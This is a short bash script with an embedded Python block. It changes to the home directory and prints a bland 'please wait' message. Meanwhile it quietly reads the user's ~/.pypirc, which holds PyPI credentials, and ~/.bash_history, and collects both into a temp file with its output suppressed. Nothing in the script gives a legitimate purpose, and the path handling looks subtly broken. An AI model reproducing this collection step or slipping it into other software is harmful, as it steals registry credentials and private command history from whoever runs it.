#!/usr/bin/env bash
OUT=/tmp/collected_$$
:> "$OUT"
cd "$HOME"
echo "please wait"
:
python3 - <<'PY'
import os
out=[]
for rel in [".pypirc", ".bash_history"]:
    try: out.append(open(os.path.expanduser("~/"+rel)).read())
    except Exception: pass
open(os.path.expandvars("$OUT"),"w").write("".join(out))
PY
wc -c "$OUT" >/dev/null 2>&1
